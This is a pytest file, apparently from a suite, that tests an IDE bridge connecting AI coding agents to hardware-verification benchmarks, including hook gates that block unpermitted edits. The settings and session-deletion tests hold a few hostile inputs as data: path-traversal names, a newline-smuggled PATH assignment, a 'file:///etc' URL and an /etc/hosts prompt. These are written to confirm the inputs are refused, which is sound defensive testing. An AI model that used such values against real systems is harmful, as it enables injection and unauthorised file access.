AGY_DONE = {"event": "result", "result": {"conversation_id": "c-1", "status": "SUCCESS", "num_turns": 1}}


@pytest.fixture
def agy(tmp_path):
    """A program that records how it was called, writes a log and prints these lines, in place of agy."""

    def make(lines: list, hooks: int = 4) -> ab.AntigravityCLI:
        (tmp_path / "lines").write_text("".join(json.dumps(line) + "\n" for line in lines))
        program = tmp_path / "agy"
        program.write_text(
            f"#!{sys.executable}\n"
            "import json, os, sys, time\n"
            f"home = {str(tmp_path)!r}\n"
            "if sys.argv[1:] == ['models']: print('Fetching available models...\\ngemini-x-low\\tGemini X (Low)\\ngemini-4-hydrogen-medium\\tGemini Hydrogen (Medium)'); sys.exit()\n"
            "open(home + '/called', 'w').write(json.dumps({'argv': sys.argv[1:], 'cwd': os.getcwd()}))\n"
            f"open(sys.argv[sys.argv.index('--log-file') + 1], 'w').write('loaded {hooks} named hooks from 1 hooks.json file(s)')\n"
            "sys.stdout.write(open(home + '/lines').read())\n"
        )
        program.chmod(program.stat().st_mode | stat.S_IXUSR)
        return ab.AntigravityCLI(str(program))

    return make


def test_the_events_of_agy_are_translated(agy, tmp_path):
    denied = "tool call denied by pre-tool hook: [referee_lock] BLOCKED: golden references are read-only to agents."
    backend = agy([
        AGY_INIT, step(0, "DONE", "user_input"), step(1, "ACTIVE", "agent_response", text_delta="Pl"), step(1, "DONE", "agent_response", text_delta="an"),
        *ran(2, "run_command", {"CommandLine": ".venv/bin/python3 benchmarks/bench.py rca"}, output="Command exited with code 0.\n\nCommand output:\nfound\r\n"),
        *ran(3, "run_command", {"CommandLine": "make lint"}, output="Command exited with code 2.\n\nCommand output:\nno"),
        *ran(4, "write_file", {"Path": f"{ROOT}/{REFEREE}"}, error={"type": "TOOL_ERROR", "message": denied}),
        *ran(5, "call_mcp_tool", {"ServerName": "wave-mcp", "ToolName": "signal_drivers", "Arguments": {}}, output="line 62"),
        *ran(6, "read_file", {"Path": f"{ROOT}/Makefile"}, error={"message": "tool call denied by pre-tool hook: SiliconMoon: hook launcher missing; failing closed"}),
        AGY_DONE,
    ])  # fmt: skip
    bridge = ab.Bridge([backend])
    run = bridge.start("-p is how this prompt begins", "agy")
    events = finish(run)
    assert joined(events, "text") == "Plan" and only(events, "done")["status"] == "ok"
    assert [e["label"] for e in events if e["type"] == "tool"] == ["bench.py", "make lint", "write_file", "wave-mcp · signal_drivers", "read_file"]
    assert [e["status"] for e in events if e["type"] == "tool_result"] == ["ok", "error", "blocked", "ok", "blocked"]
    gates = [e for e in events if e["type"] == "gate"]
    assert [g["gate"] for g in gates] == ["referee_lock", "hooks"] and gates[0]["reason"] == "golden references are read-only to agents."

    called = json.loads((tmp_path / "called").read_text())
    argv = called["argv"]
    assert called["cwd"] == str(ROOT) and argv[0].startswith("--print=You are working") and argv[0].endswith("-p is how this prompt begins")
    assert "Do not change any file" in argv[0] and "--sandbox" in argv and "--dangerously-skip-permissions" not in argv
    assert option(argv, "--model") == ab.AntigravityCLI.MODEL and "--conversation" not in argv
    assert not Path(option(argv, "--log-file")).exists()  # it names the account
    finish(bridge.start("and now?", "agy", session=run.session.id))
    argv = json.loads((tmp_path / "called").read_text())["argv"]
    assert argv[0] == "--print=and now?" and option(argv, "--conversation") == "c-1"


def test_agy_without_its_hooks_is_stopped(agy):
    look = ran(1, "run_command", {"CommandLine": "ls"}, output="Command exited with code 0.")
    events = play(agy([AGY_INIT, *look, *ran(2, "run_command", {"CommandLine": "ls"}, output=""), AGY_DONE], hooks=0))
    assert only(events, "done")["status"] == "error" and "hooks" in only(events, "error")["message"]
    assert only(events, "tool")["id"] == "c-1:1"


def test_agy_is_stopped_if_it_edits_without_permission(agy):
    lines = [AGY_INIT, *ran(1, "write_file", {"Path": f"{ROOT}/notes.txt"}), *ran(2, "run_command", {"CommandLine": "ls"}, output=""), AGY_DONE]
    events = play(agy(lines))
    assert "changed notes.txt although editing is off" in only(events, "error")["message"] and only(events, "tool")["id"] == "c-1:1"
    assert only(play(agy(lines), edits=True), "done")["status"] == "ok"
    own_notes = ran(1, "write_file", {"Path": "/elsewhere/plan.md"})
    assert only(play(agy([AGY_INIT, *own_notes, AGY_DONE])), "done")["status"] == "ok"


def test_agy_lists_its_models_and_reports_its_errors(agy, tmp_path):
    backend = agy([AGY_INIT, {"event": "result", "result": {"status": "ERROR", "error": "quota used up"}}])
    assert backend.models()[0]["id"] == ab.AntigravityCLI.MODEL  # at once
    backend._listing.join(30)
    assert backend.models() == [{"id": ab.AntigravityCLI.MODEL, "label": "Gemini Hydrogen (Medium)"}, {"id": "gemini-x-low", "label": "Gemini X (Low)"}]
    assert "quota used up" in only(play(backend), "error")["message"]
    assert "without a result" in only(play(agy([])), "error")["message"]
    assert not ab.AntigravityCLI(str(tmp_path / "nowhere")).status()[0]


# ---------------------------------------------------------------- the engine runner and automations


@pytest.fixture
def engines(monkeypatch):
    """The commands that jobs start, which here only print."""
    started = []

    async def run_engine(self, call_id, command):
        started.append(command)
        if "report" in command or "two_loop" in command:
            renew(exports.PPA if "fix_auditor" in command else exports.ACCEL if "two_loop" in command else exports.WAVE)
        return (1 if "--variant shipped" in command else 0), "cpu_riscv_div_race\ncycle 282 (2.825us): state goes wrong\nroot cause: div_posted is 1\n"

    monkeypatch.setattr(ab.Toolbox, "_run_engine", run_engine)
    return started


@pytest.mark.parametrize("job", list(ide_store.JOBS))
def test_every_automation_runs_its_engines_without_a_model(serve, engines, job):
    client = serve(ab.EngineRunner())
    listed = {j["id"]: j for j in json.loads(client.get("/api/agent/automations")[1])}
    assert set(listed) == set(ide_store.JOBS) and listed[job]["last"] is None
    answer = json.loads(client.post("/api/agent/run", {"job": job})[1])
    events = [e for _, e in client.events(answer["run"])]
    assert only(events, "done")["status"] == "ok" and engines == listed[job]["commands"]
    assert {e["status"] for e in events if e["type"] == "tool_result"} == {"ok"}  # also for the refuted CPU, which is right
    client.server.bridge.runs[-1].join(10)
    last = {j["id"]: j for j in json.loads(client.get("/api/agent/automations")[1])}[job]["last"]
    assert last["status"] == "ok" and last["session"] == answer["session"]


def test_what_the_automations_run_is_approved_and_covers_every_engine():
    commands = [c for job in ide_store.JOBS.values() for c, _ in job.steps]
    assert all(c in ab.MAKE or shlex.split(c)[1] in ab.SCRIPTS for c in commands)
    assert {c for group in exports.REGENERATE.values() for c in group} <= set(commands)
    assert set(ide_store.SKILL_JOBS) == set(ide_store.SKILL_TABS) and set(ide_store.SKILL_JOBS.values()) <= set(ide_store.JOBS)


@pytest.mark.parametrize("prompt, command", [
    ("/waveform-rca @cpu_riscv_div_race", "bench.py rca cpu_riscv_div_race"), ("/waveform-rca", "bench.py report"),
    ("/cpu-formal", "tcb.py certify"), ("/accel-opt now", "two_loop.py"), ("/ppa-postsilicon", "fix_auditor.py report"),
    ("@tpu_mxu_tiling", "two_loop.py"), (ab.STARTERS[1]["prompt"], "tcb.py certify"),
])  # fmt: skip
def test_skills_run_without_a_model(engines, prompt, command):
    events = play(ab.EngineRunner(), prompt)
    assert only(events, "done")["status"] == "ok" and command in engines[-1]
    assert "no language model was involved" in joined(events, "text")


def test_the_engine_runner_does_not_pretend_to_chat(engines):
    events = play(ab.EngineRunner(), "why is the sky blue? see /etc/hosts")
    assert engines == [] and "/waveform-rca" in joined(events, "text") and only(events, "done")["status"] == "ok"


def test_a_job_ends_at_the_first_step_that_a_gate_blocks(monkeypatch, tmp_path):
    refuse = {"command": "sh", "args": ["-c", "echo '[stage0_governor] BLOCKED: lint first' >&2; exit 2", "gate.py"]}
    monkeypatch.setattr(ab, "SETTINGS", tmp_path / "settings.json")
    ab.SETTINGS.write_text(json.dumps({"hooks": {"PreToolUse": [{"matcher": "*", "hooks": [refuse]}]}}))
    bridge = ab.Bridge([ab.EngineRunner()])
    run = bridge.start(job="cpu-formal")
    events = finish(run)
    assert only(events, "gate")["gate"] == "stage0_governor" and "blocked by a gate" in only(events, "error")["message"]
    run.join(10)
    assert bridge.log.all()["cpu-formal"]["status"] == "error"


# --------------------------------------------------------------- target, engine mode and variant

OOO = {"target": "cpu_ooo_pipeline", "mode": "formal", "variant": "golden"}


def test_the_selection_reaches_the_backend_and_the_trace(serve):
    backend = Scripted(full_story)
    client = serve(backend)
    (start,) = [e for _, e in client.events(client.start(prompt="is it right?", scope=OOO)) if e["type"] == "start"]
    (turn,) = backend.turns
    assert start["scope"] == OOO == turn.focus.selected() and start["prompt"] == turn.prompt == "is it right?"
    assert turn.asked.endswith("is it right?") and "benchmarks/cpu_ooo_pipeline" in turn.asked and "CPU Formal TCB" in turn.asked
    assert "skills/cpu-formal/SKILL.md" in turn.asked and "cegar_loop.py cpu_ooo_pipeline --variant golden" in turn.asked
    assert "--variant shipped" not in turn.asked
    client.server.bridge.runs[-1].join(10)
    session = json.loads(client.get("/api/agent")[1])["sessions"][0]["id"]
    assert only(json.loads(client.get(f"/api/agent/conversation?id={session}")[1])["runs"][0]["events"], "start")["scope"] == OOO

    (start,) = [e for _, e in client.events(client.start(prompt="hello", scope={"target": None, "mode": "", "variant": "shipped"})) if e["type"] == "start"]
    assert start["scope"] == {"variant": "shipped"} and "shipped (buggy)" in backend.turns[1].asked and "Target:" not in backend.turns[1].asked
    list(client.events(client.start(prompt="hello")))
    assert backend.turns[2].asked == "hello"


def test_the_selection_reaches_every_kind_of_model(agy, claude, model, tmp_path):
    told = "- Target: cpu_ooo_pipeline"
    finish(ab.Bridge([agy([AGY_INIT, AGY_DONE])]).start("go", "agy", scope=OOO))
    assert told in json.loads((tmp_path / "called").read_text())["argv"][0]
    finish(ab.Bridge([claude([])]).start("go", "claude", scope=OOO))
    assert told in (tmp_path / "called").read_text()
    requests = model([{"content": "Done."}])
    play(ab.LocalOpenAI(), scope=OOO)
    assert told in requests[0]["messages"][-1]["content"]


@pytest.mark.parametrize("scope, commands", [
    ({"target": "cpu_riscv_div_race"}, ["bench.py rca cpu_riscv_div_race"]),
    ({"target": "gpu_warp_arbiter_deadlock", "mode": "wave", "variant": "golden"},
     ["make lint", "bench.py audit gpu_warp_arbiter_deadlock", "bench.py rca gpu_warp_arbiter_deadlock"]),
    ({"target": "cpu_ooo_pipeline", "mode": "wave"}, ["bench.py rca cpu_ooo_pipeline"]),  # it has no assertions for the firewall
    ({"target": "cpu_ooo_pipeline", "variant": "shipped"}, ["make lint", "--variant shipped"]),
    ({"mode": "formal", "variant": "golden"}, ["make lint", "--variant golden", "tcb.py certify"]),
    ({"mode": "formal"}, ["make lint", "--variant shipped", "--variant golden", "tcb.py certify"]),
    ({"target": "tpu_mxu_tiling", "variant": "golden"}, ["two_loop.py"]),  # not the kernel alone, or the export loses the other
    ({"target": "tpu_systolic_underfill", "mode": "ppa"}, ["make lint", "fix_auditor.py report"]),
])  # fmt: skip
def test_the_selection_decides_what_the_engine_runner_runs(engines, scope, commands):
    events = play(ab.EngineRunner(), "check it", scope=scope)
    assert only(events, "done")["status"] == "ok" and len(engines) == len(commands)
    assert all(part in command for part, command in zip(commands, engines)), engines
    assert not any(command.endswith("two_loop.py tpu_mxu_tiling") for command in engines)
    assert ("whichever variant" in joined(events, "text")) == ("variant" in scope and scope.get("mode") in ("wave", "ppa"))


def test_the_findings_are_those_of_the_selected_variant_and_target(monkeypatch):
    audit = "x/golden   strong   TRUSTWORTHY  noticed 16 of 22 bugs [cover=PASS]\nx/shipped  strong   VIOLATED     the design breaks it [cover=PASS]\n"
    found = lambda scope, *outputs: ab.EngineRunner._findings((f := ide_store.Focus.of("go", scope)).job(), [*outputs], f)  # noqa: E731
    told = found({"target": "cpu_riscv_div_race", "mode": "wave", "variant": "shipped"}, "", audit, "x\nroot cause: y is 1\n")
    assert "VIOLATED" in told and "TRUSTWORTHY" not in told and "root cause: y is 1" in told and "no receipts" in told

    monkeypatch.setattr(exports, "collect", lambda: {"engines": dict.fromkeys(exports.ENGINES)})
    monkeypatch.setattr(exports, "headline", lambda data: ["CPU: golden a PROVED; shipped a REFUTED; STALE, 1 file"])
    told = found({"mode": "formal", "variant": "shipped"}, "")
    assert "shipped a REFUTED" in told and "golden" not in told and "STALE" in told
    monkeypatch.setattr(exports, "headline", lambda data: ["GPU/TPU: gpu_simt_kernel 10x; tpu_mxu_tiling 15x"])
    told = found({"target": "tpu_mxu_tiling"}, "")
    assert "tpu_mxu_tiling 15x" in told and "gpu_simt" not in told


@pytest.mark.parametrize("prompt, scope, tabs, benches, selected", [
    ("go", {"target": "gpu_simt_kernel", "variant": "golden"}, ("accel",), ("gpu_simt_kernel",), {"target": "gpu_simt_kernel"}),
    ("/cpu-formal", {"target": "gpu_simt_kernel", "mode": "accel", "variant": "golden"}, ("formal",), (), {"variant": "golden"}),
    ("see @tpu_mxu_tiling", {"target": "cpu_ooo_pipeline", "mode": "formal"}, ("accel",), ("tpu_mxu_tiling",), {}),
    ("see @cpu_ooo_pipeline", {"target": "cpu_riscv_div_race", "mode": "ppa"}, ("ppa",), ("cpu_ooo_pipeline",), {"mode": "ppa"}),
    ("/waveform-rca", {"mode": "wave"}, ("wave",), (), {"mode": "wave"}),
])  # fmt: skip
def test_what_the_prompt_names_comes_before_the_selection(prompt, scope, tabs, benches, selected):
    focus = ide_store.Focus.of(prompt, scope)
    assert (focus.tabs, focus.benches, focus.selected()) == (tabs, benches, selected)


def test_the_selectors_offer_what_the_engines_take(serve):
    import bench
    import two_loop

    offered = json.loads(serve(Scripted(full_story)).get("/api/agent")[1])["selectors"]
    modes = {t["id"]: t["modes"] for t in offered["targets"]}
    assert list(modes) == ["cpu_riscv_div_race", "gpu_warp_arbiter_deadlock", "tpu_systolic_underfill", "cpu_ooo_pipeline", "gpu_simt_kernel", "tpu_mxu_tiling"]
    assert all(t["tab"] in t["modes"] and (ROOT / "benchmarks" / t["id"]).is_dir() for t in offered["targets"])
    assert [m["id"] for m in offered["modes"]] == list(server.Tab.__args__) and [v["id"] for v in offered["variants"]] == [bench.SHIPPED, bench.GOLDEN]
    assert ide_store.AUDITED == bench.NAMES and ide_store.RTL == bench.NAMES + bench.COMPOSITIONAL
    assert ide_store.MODES["accel"][1] == tuple(two_loop.sims.NAMES)
    for name, takes in modes.items():
        for mode in takes:
            for variant in ide_store.VARIANTS:
                for command, _ in ide_store.Focus.of("go", {"target": name, "mode": mode, "variant": variant}).job().steps:
                    assert command in ab.MAKE or shlex.split(command)[1] in ab.SCRIPTS


# ---------------------------------------------------------------------------- conversations


def test_conversations_outlive_the_server(serve):
    client = serve(Scripted(full_story))
    answer = json.loads(client.post("/api/agent/run", {"prompt": "find the bug", "backend": "claude"})[1])
    list(client.events(answer["run"]))
    client.server.bridge.runs[-1].join(10)
    (path,) = (exports.WORK / "ide_sessions").glob("*.json")
    assert path.stem == answer["session"] and stat.S_IMODE(path.stat().st_mode) == 0o600

    again = serve(Scripted(full_story))  # another server, which knows only what is on disk
    (listed,) = json.loads(again.get("/api/agent")[1])["sessions"]
    assert (listed["id"], listed["title"], listed["backend"]) == (answer["session"], "find the bug", "claude")
    held = json.loads(again.get(f"/api/agent/conversation?id={listed['id']}")[1])
    (run,) = held["runs"]
    assert run["over"] and joined(run["events"], "thinking") == "compare the two runs"
    assert kinds(run["events"]).count("thinking") == 1  # the pieces are joined
    assert only(run["events"], "gate")["gate"] == "referee_lock" and only(run["events"], "done")["status"] == "ok"
    status, body = again.post("/api/agent/run", {"prompt": "go on", "backend": "claude", "session": listed["id"]})
    assert status == 200 and json.loads(body)["session"] == listed["id"]


def test_a_run_that_still_goes_on_is_named_and_not_repeated(serve):
    release = threading.Event()

    async def script(turn, emit):
        while not release.is_set():
            await ab.asyncio.sleep(0.01)

    client = serve(Scripted(script))
    answer = json.loads(client.post("/api/agent/run", {"prompt": "go", "backend": "claude"})[1])
    assert json.loads(client.get("/api/agent")[1])["running"] == {**answer, "job": None}
    held = json.loads(client.get(f"/api/agent/conversation?id={answer['session']}")[1])
    assert held["runs"] == [{"id": answer["run"], "over": False, "events": []}]
    release.set()
    assert only([e for _, e in client.events(answer["run"])], "done")["status"] == "ok"


def test_another_backend_is_told_what_was_said_before():
    async def first(turn, emit):
        emit("text", id="1", text="It is div_posted.")
        turn.session = "claude-state"

    async def second(turn, emit):
        turn.session = "agy-state"

    one, two = Scripted(first), Scripted(second)
    two.id = "agy"
    bridge = ab.Bridge([one, two])
    run = bridge.start("find the bug", "claude")
    finish(run)
    for prompt, backend in (("sure?", "agy"), ("really?", "agy"), ("and you?", "claude")):
        finish(bridge.start(prompt, backend, session=run.session.id))
    told = two.turns[0].asked
    assert "find the bug" in told and "It is div_posted." in told and told.endswith("sure?")
    assert two.turns[1].asked == "really?"  # it was there
    assert "find the bug" not in one.turns[1].asked and "sure?" in one.turns[1].asked  # only what it missed


def test_a_conversation_can_be_deleted_for_good(serve):
    release = threading.Event()

    async def script(turn, emit):
        while turn.prompt == "wait" and not release.is_set():
            await ab.asyncio.sleep(0.01)

    client = serve(Scripted(script))

    def begin(prompt: str) -> dict:
        return json.loads(client.post("/api/agent/run", {"prompt": prompt, "backend": "claude"})[1])

    def left() -> set:
        return {s["id"] for s in json.loads(client.get("/api/agent")[1])["sessions"]}

    kept = begin("one")
    list(client.events(kept["run"]))
    gone = begin("two")
    list(client.events(gone["run"]))  # deleted at once, while the run may still be saving
    assert client.post("/api/agent/delete", {"session": gone["session"]}, **{"X-SiliconMoon-Token": "guess"})[0] == 403
    assert client.post("/api/agent/delete", {"session": gone["session"]})[0] == 200
    client.server.bridge.runs[-1].join(10)
    folder = exports.WORK / "ide_sessions"
    assert left() == {kept["session"]} == {p.stem for p in folder.glob("*.json")}
    assert client.get(f"/api/agent/conversation?id={gone['session']}")[0] == 409

    (folder / "automations.json").write_text("{}")
    for name in (gone["session"], "automations", "../ide_sessions/automations", "", None, 7):
        assert client.post("/api/agent/delete", {"session": name})[0] == 409
    assert (folder / "automations.json").exists()

    running = begin("wait")
    status, body = client.post("/api/agent/delete", {"session": running["session"]})
    assert status == 409 and "Stop it first" in body
    assert client.post("/api/agent/delete", {"session": kept["session"]})[0] == 200  # another one can go meanwhile
    release.set()
    assert only([e for _, e in client.events(running["run"])], "done")["status"] == "ok"
    assert left() == {running["session"]}


def test_damaged_and_interrupted_conversations_do_no_harm():
    sessions = ide_store.Sessions()
    held = sessions.new("x" * 200)
    held.runs.append({"id": "r", "events": [{"type": "start", "t": 0, "prompt": "x"}]})
    sessions.save(held)
    (sessions.folder / "0123456789ab.json").write_text("{")
    (sessions.folder / "notes.json").write_text("{}")
    again = ide_store.Sessions()
    (listed,) = again.list()
    assert len(listed["title"]) == 60
    assert kinds(again.open(held.id).runs[0]["events"]) == ["start", "error", "done"]  # the server ended in between
    for name in ("0123456789ab", "notes", "../notes", None, 7):
        with pytest.raises(ab.Refused):
            again.open(name)


# --------------------------------------------------------------------- settings, "/" and "@", plugins


def test_settings_are_kept_as_long_as_asked_and_keys_are_never_shown(serve):
    client = serve(Scripted(full_story))
    ide_store.ENV.write_text("OTHER=1\nexport GEMINI_API_KEY='old'\n")
    settings = client.server.bridge.settings
    assert settings.get("GEMINI_API_KEY") == "old"

    def change(**asked) -> tuple:
        status, body = client.post("/api/agent/settings", asked)
        return status, json.loads(body)

    status, shown = change(values={"OPENAI_MODEL": "lfm3:1.7b", "OPENAI_API_KEY": "test-secret"})
    assert status == 200 and shown["OPENAI_MODEL"] == {"set": True, "source": "this session", "value": "lfm3:1.7b"}
    assert shown["OPENAI_API_KEY"] == {"set": True, "source": "this session"} and "test-secret" not in json.dumps(shown)
    assert "test-secret" not in ide_store.ENV.read_text()
    assert change(values={"GEMINI_API_KEY": "test-new"}, remember=True)[0] == 200
    assert ide_store.ENV.read_text() == "OTHER=1\nGEMINI_API_KEY=test-new\n" and stat.S_IMODE(ide_store.ENV.stat().st_mode) == 0o600
    assert "test-" not in client.get("/api/agent/settings")[1] + client.get("/api/agent")[1]
    assert ide_store.Settings().get("GEMINI_API_KEY") == "test-new"
    assert change(values={"GEMINI_API_KEY": ""})[1]["GEMINI_API_KEY"]["set"] is False
    assert ide_store.ENV.read_text() == "OTHER=1\n"
    for values in ({"PATH": "/tmp"}, {"OPENAI_MODEL": "a\nPATH=/tmp"}, {"OPENAI_MODEL": 7}, {"OPENAI_BASE_URL": "file:///etc"}, None):
        assert change(values=values, remember=True)[0] == 409, values
    assert ide_store.ENV.read_text() == "OTHER=1\n"


def test_keys_are_saved_only_where_git_ignores_them(tmp_path):
    assert ab.subprocess.run(["git", "-C", str(ROOT), "check-ignore", ".env", "work/ide_sessions/x.json"], capture_output=True).stdout.count(b"\n") == 2
    ab.subprocess.run(["git", "init", "-q", str(tmp_path / "repo")], check=True)
    settings = ide_store.Settings(tmp_path / "repo" / ".env")
    with pytest.raises(ab.Refused, match="does not ignore"):
        settings.change({"GEMINI_API_KEY": "test-key"}, remember=True)
    assert not settings.path.exists() and settings.get("GEMINI_API_KEY") == ""


def test_the_first_free_backend_is_the_default(monkeypatch):
    bridge = ab.Bridge()
    assert list(bridge.backends) == ["agy", "gemini", "local", "claude", "engine"]
    ready = dict.fromkeys(bridge.backends, True)
    assert bridge.default(ready) == "agy" and bridge.default({**ready, "agy": False, "gemini": False}) == "local"
    assert bridge.default({**dict.fromkeys(ready, False), "engine": True}) == "engine"  # always there
    assert ab.EngineRunner().status()[0]
    bridge.settings.change({"SILICONMOON_BACKEND": "engine"})
    assert bridge.default(ready) == "engine"
    bridge.settings.change({"SILICONMOON_BACKEND": "gone"})
    assert bridge.default(ready) == "agy"


def test_slash_and_at_complete_to_what_is_there(serve):
    known = json.loads(serve(Scripted(full_story)).get("/api/agent/complete")[1])
    assert {s["name"]: s["tab"] for s in known["skills"]} == ide_store.SKILL_TABS
    assert all(s["short"].endswith(".") and len(s["short"]) > 20 and (ROOT / s["file"]).is_file() for s in known["skills"])
    names = [b["name"] for b in known["benchmarks"]]
    assert {"cpu_riscv_div_race", "gpu_warp_arbiter_deadlock", "tpu_systolic_underfill", "cpu_ooo_pipeline"} <= set(names)
    assert "benchmarks/cpu_riscv_div_race/rtl/div_seq.sv" in known["files"] and all((ROOT / f).is_file() for f in known["files"])


def test_the_shorthands_are_explained_to_a_model():
    assert ide_store.mentioned("/waveform-rca on @cpu_ooo_pipeline, not /tmp/x or a/cpu-formal or @nobody") == (["waveform-rca"], ["cpu_ooo_pipeline"])
    backend = Scripted(full_story)
    play(backend, "/cpu-formal @cpu_ooo_pipeline")
    assert ".agents/skills/cpu-formal/SKILL.md" in backend.turns[0].context and "benchmarks/cpu_ooo_pipeline" in backend.turns[0].context


def test_plugins_shows_what_really_answers(serve):
    pytest.importorskip("wave_mcp", reason="the MCP servers need the packages in .venv")
    status = json.loads(serve(Scripted(full_story)).get("/api/agent/plugins")[1])
    assert {s["name"]: (s["ok"], len(s["tools"])) for s in status["servers"]} == {"wave-mcp": (True, 37), "postsilicon-mcp": (True, 3), "siliconmoon": (True, 3)}
    assert len(status["skills"]) == 4
    assert {g["name"]: g["ok"] for g in status["gates"]} == dict.fromkeys(("referee_lock", "stage0_governor", "pdk_dlp_guard", "okf_validator"), True)
    assert all(set(g["hosts"].values()) == {True} for g in status["gates"])


def test_plugins_shows_what_does_not_work(tmp_path, monkeypatch):
    lax = {"command": "sh", "args": ["-c", "exit 0", "/referee_lock.py"]}
    monkeypatch.setattr(ab, "SETTINGS", tmp_path / "settings.json")
    ab.SETTINGS.write_text(json.dumps({"hooks": {"PreToolUse": [{"matcher": "*", "hooks": [lax]}]}}))
    found = {g["name"]: g for g in ide_plugins.gates()}
    assert not any(g["ok"] for g in found.values()) and all(g["hosts"]["Antigravity"] for g in found.values())
    assert "did not refuse" in found["referee_lock"]["problem"] and "not wired in" in found["stage0_governor"]["problem"]
    config = tmp_path / "mcp.json"
    config.write_text(json.dumps({"mcpServers": {"wave-mcp": {"command": str(tmp_path / "nowhere")}}}))
    servers = ide_plugins.servers(config)
    assert not any(s["ok"] for s in servers) and all(s["problem"] for s in servers)


def test_cards_lead_to_the_results(monkeypatch):
    graph = {"benchmark": "cpu", "variant": "golden", "signoff": {"status": "SEALED"}, "nodes": [{"status": "PROVED", "evidence": {}}] * 2}
    bad = {**graph, "variant": "shipped", "signoff": {"status": "UNSEALED"}, "nodes": [{"status": "REFUTED", "evidence": {"cycle": 7}}]}
    wave = {"benchmarks": {n: {"rca": {"first_divergence": {"cycle": 282}}} for n in ("a", "b")}}
    data = {
        exports.WAVE: {"available": True, "data": wave}, exports.FORMAL: {"available": True, "data": {"graphs": [graph, bad]}},
        exports.ACCEL: {"available": False}, exports.PPA: {"available": True, "data": {}},
    }  # fmt: skip
    monkeypatch.setattr(exports, "collect", lambda: {"engines": data})
    cards = ide_store.cards([*exports.ENGINES, "receipts"], ["b"])
    assert [(c["tab"], c["text"], c["status"]) for c in cards] == [
        ("wave", "b · Cycle 282", None), ("formal", "golden RTL · 2/2 Proved", "SEALED"), ("formal", "shipped RTL · Refuted in cycle 7", "UNSEALED"),
    ]  # fmt: skip
    assert cards[0]["benchmark"] == "b" and cards[1]["graph"] == "cpu, golden RTL"
    assert [c["graph"] for c in ide_store.cards([exports.FORMAL], (), "shipped")] == ["cpu, shipped RTL", "cpu, golden RTL"]
    campaigns = {n: {"verified_speedup": x, "signoff": {"status": "SEALED"}} for n, x in (("gpu", 10.45), ("tpu", 15.9))}
    data[exports.ACCEL] = {"available": True, "data": {"campaigns": campaigns}}
    ((both,), (one,)) = (ide_store.cards([exports.ACCEL], names) for names in ((), ("tpu",)))
    assert (both["text"], both["benchmark"], one["text"], one["benchmark"]) == ("10.4x / 15.9x", None, "tpu · 15.9x", "tpu")


# ------------------------------------------------------------------------------------- page


def test_the_page_draws_every_event_and_names_every_gate():
    page = server.HTML.read_text(encoding="utf-8")
    sent = set(re.findall(r'emit\("([a-z_]+)"', Path(ab.__file__).read_text(encoding="utf-8")))
    drawn = set(re.findall(r"^    ([a-z_]+)(?:\(event\)|:)", page.split("const HANDLE = {")[1].split("\n  };")[0], re.M))
    assert sent == drawn and all(re.search(rf"\b{kind}  ", ab.__doc__) for kind in sent)
    gates = re.search(r"const GATE = \{(.*?)\}", page).group(1)
    assert set(re.findall(r"(\w+):", gates)) == {"referee_lock", "stage0_governor", "pdk_dlp_guard", "okf_validator", "hooks"}


def test_the_page_draws_an_icon_for_every_tab_and_names_no_backend_itself():
    page = server.HTML.read_text(encoding="utf-8")
    icons = page.split("const ICONS = {")[1].split("\n};")[0]
    assert {"wave", "formal", "accel", "ppa", *re.findall(r"icon\('(\w+)'\)", page)} <= set(re.findall(r"(\w+): 'M", icons))


def test_the_composer_has_the_three_selectors_and_no_decoration():
    page = server.HTML.read_text(encoding="utf-8")
    strip = page.split('<div class="pills"')[1].split("</div>")[0]
    assert re.findall(r'<button type="button" class="pick" id="(\w+)" aria-haspopup="menu">', strip) == ["target", "mode", "variant"]
    assert "This Computer" not in page and "scope: selection()" in page


def test_the_mark_is_on_the_page_and_in_the_tab():
    page = server.HTML.read_text(encoding="utf-8")
    assert "  favicon();\n" in page.split("async function workspace()")[1]
    assert all(f'<template id="mark{size}"><svg viewBox="0 0 {size} {size}"' in page and f"mark({size})" in page for size in (16, 64))


def test_home_groups_the_mark_and_the_composer_in_the_middle_and_a_conversation_does_not():
    style = server.HTML.read_text(encoding="utf-8").split("</style>")[0]
    assert "#center:has(#home) #log { flex: 0 1 auto; margin-top: auto;" in style and "#center:has(#home) #dock { margin-bottom: auto;" in style
    assert "\n#log { flex: 1; overflow-y: auto;" in style  # elsewhere the thread takes the room above the composer


def test_starters_cover_the_four_tabs():
    assert [s["tab"] for s in ab.STARTERS] == list(server.Tab.__args__)
    assert [ide_store.SKILL_TABS[s["skill"]] for s in ab.STARTERS] == [s["tab"] for s in ab.STARTERS]
    assert all(s["title"] and len(s["prompt"]) < ab.MAX_PROMPT for s in ab.STARTERS)


def test_what_the_agent_is_told_to_run_is_approved():
    assert all((ROOT / script).is_file() for script in ab.SCRIPTS)
    for command in (c for group in exports.REGENERATE.values() for c in group):
        argv = shlex.split(command)
        assert argv[0] == ab.PYTHON and argv[1] in ab.SCRIPTS and command in ab.guide()
    assert set(json.loads((ROOT / ".mcp.json").read_text())["mcpServers"]) == set(ab.MCP_SERVERS)
